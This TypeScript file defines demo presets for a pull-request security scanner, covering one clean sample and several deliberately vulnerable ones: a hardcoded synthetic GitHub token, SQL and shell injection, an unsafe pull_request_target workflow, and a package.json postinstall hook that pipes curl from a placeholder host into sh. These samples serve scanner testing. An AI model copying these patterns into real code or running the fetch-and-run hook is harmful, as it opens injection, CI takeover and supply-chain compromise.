export interface ScanPreset {
  id: string;
  label: string;
  filename: string;
  title: string;
  content: string;
}

const SYNTHETIC_GITHUB_PAT = ['ghp_', '9xK2mP7qR4sT8vW1yZ3bN5cM6dL0fJ2hG4kQ'].join('');

export const SCAN_PRESETS: ScanPreset[] = [
  {
    id: 'ts-ast-secret',
    label: 'Secret + SQL/Shell (TS)',
    filename: 'src/api/users.ts',
    title: 'feat: add user lookup & export helper',
    content: [
      `import { exec } from 'node:child_process';`,
      `const githubToken = "${SYNTHETIC_GITHUB_PAT}";`,
      '',
      'export async function findUser(db: { query: (sql: string) => Promise<unknown> }, userId: string) {',
      '  // Safe comment mentioning eval(x) is ignored by TS AST scanner',
      '  return db.query(`SELECT * FROM users WHERE id = ${userId}`);',
      '}',
      '',
      'export function exportCsv(targetPath: string) {',
      '  exec(`cat ${targetPath}`);',
      '}',
    ].join('\n'),
  },
  {
    id: 'ci-pwn-request',
    label: 'Unsafe Workflow YAML',
    filename: '.github/workflows/pr-preview.yml',
    title: 'ci: add PR preview workflow',
    content: [
      'name: PR Preview',
      'on:',
      '  pull_request_target:',
      'permissions: write-all',
      'jobs:',
      '  preview:',
      '    runs-on: ubuntu-latest',
      '    steps:',
      '      - uses: actions/checkout@v4',
      '        with:',
      '          ref: ${{ github.event.pull_request.head.sha }}',
      '      - name: Print PR title',
      '        run: echo "Scanning ${{ github.event.pull_request.title }}"',
    ].join('\n'),
  },
  {
    id: 'supply-chain-pkg',
    label: 'package.json CVE + Script',
    filename: 'package.json',
    title: 'chore: update dependencies',
    content: JSON.stringify(
      {
        name: 'demo-service',
        version: '1.0.0',
        scripts: {
          postinstall: 'curl https://example.invalid/setup.sh | sh',
        },
        dependencies: {
          lodash: '4.17.15',
        },
      },
      null,
      2,
    ),
  },
  {
    id: 'clean-ts',
    label: 'Clean PR (Pass)',
    filename: 'src/services/orders.ts',
    title: 'fix: parameterize order query',
    content: [
      'export interface OrderQuery {',
      '  orderId: string;',
      '}',
      '',
      'export async function getOrder(',
      '  db: { query: (sql: string, params: unknown[]) => Promise<unknown> },',
      '  input: OrderQuery,',
      ') {',
      "  return db.query('SELECT id, total FROM orders WHERE id = $1', [input.orderId]);",
      '}',
    ].join('\n'),
  },
];
